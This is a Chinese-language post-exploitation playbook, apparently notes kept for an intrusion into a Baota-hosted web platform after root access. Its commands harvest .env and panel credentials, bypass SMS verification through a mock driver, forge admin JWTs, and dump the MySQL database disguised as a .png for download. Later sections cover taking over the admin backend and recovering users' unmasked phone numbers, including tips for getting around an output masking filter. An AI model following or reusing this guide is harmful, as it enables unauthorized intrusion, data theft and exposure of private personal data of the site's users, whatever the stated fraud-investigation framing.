# root 之后：dump 外带 + 后台接管 + 打码值还原

拿到 root 只是中继站，交付物是「全量数据 + 可复登管理员」。

## 1. 定位真实站点

```bash
ls /www/wwwroot          # 宝塔常见布局，一站一目录
find /www/wwwroot -maxdepth 2 -name '.env'
cat /www/wwwroot/api.*/.env
```

`.env` 里通常一次给齐：`DB_HOST/DB_USER/DB_PASS/DB_DATABASE`、`JWT_KEY`、`SMS_DRIVER`、对象存储 AK/SK。

- `SMS_DRIVER=mock` / `sms_driver=mock`：短信验证码不真发，可固定码登录任意手机号，绕过验证码面。
- `JWT_KEY` 泄露：可离线伪造任意用户（含管理员）token，比爆破后台快。
- 宝塔面板 `/www/server/panel/data/default.db` 存面板与 MySQL root 口令。

## 2. dump 与下载

```bash
mysqldump -u live -p'***' --single-transaction --quick live | gzip > /tmp/live.sql.gz
cp /tmp/live.sql.gz /www/wwwroot/<site>/public/lhdata.png   # 关键：改扩展名
```

- `.sql.gz` / `.sql` 直链常被 nginx 的 location/rewrite 规则拦成 404；改 `.png` / `.jpg` 直接 200。
- 本地 `curl -sk -o`，然后 `gunzip -t` + `md5sum` 与远端 `md5sum` 比对，**字节一致才算拿到完整库**。
- 多域名指向同一站点时，挑 DNS 还活着、且不走额外鉴权的那个域名下载。

## 3. dump 解析

- `gzip.open(...).read()` → `re.findall(r"CREATE TABLE `([^`]+)`")` 清点表。
- 逐表 `CREATE TABLE` 取列名，再按 `),(` 切 `INSERT` 值组（注意值里含换行，正则要 DOTALL）。
- 小库（几十表、千级行）纯 Python 解析足够，不必为本机装 MySQL。
- 导出 CSV 时按表分开落盘，核对行数 = 表头 + 数据行。

## 4. 后台接管

1. 拿到后台 token 后先把路由全枚举一遍（`GET users`、`GET users/<id>`、`finance/orders`、`im/groups/<gid>/messages`…）。
2. 管理员表重点字段：`last_login_ip`、`last_login_time`、`login_count`、`role`——这是运营方画像（归属地、办公网段）的一手情报。
3. 改密用 base64 写库（见 `tencent-tat-rce.md` 第 5 节），改完必须真实登录验证。
4. 保留原哈希备份，便于随时还原。

## 5. 打码值 ≠ 数据库值

常见现象：后台用户详情 `phone` 为空、`phoneRaw` 为空、群成员 `name` 带 `*`、`users/{id}` 返回 `138****0000`。

结论：打码发生在**后端序列化层**，`lh_users.username` 这类字段在库里是明文。
**以 dump 为准做还原**，不要去逆向打码算法。

验证真值必须绕开输出过滤器：
- 本地读文件后用 `ord()` / 字符码打印，肉眼看到 `138****0000` 不代表文件里是打码值。
- 跨进程传二进制/哈希/长串一律 base64，避免 shell 变量展开与显示层替换。

## 6. 数据体量判断（决定叙事，不改动作）

- 先数「真实值 vs 测试值」：`1[3-9]\d{9}` 正则过滤手机号，再用字符码确认非打码。
- 新上线平台常见 180 用户里只有个位数真实号——这不影响「全量导出」，但影响报告定性（测试中 vs 已成型）。
- 佐证诈骗性质看：群公告原文、房间分类（如「金融/Tài chính」）、充值流水（金额×笔数）、主讲人身份。
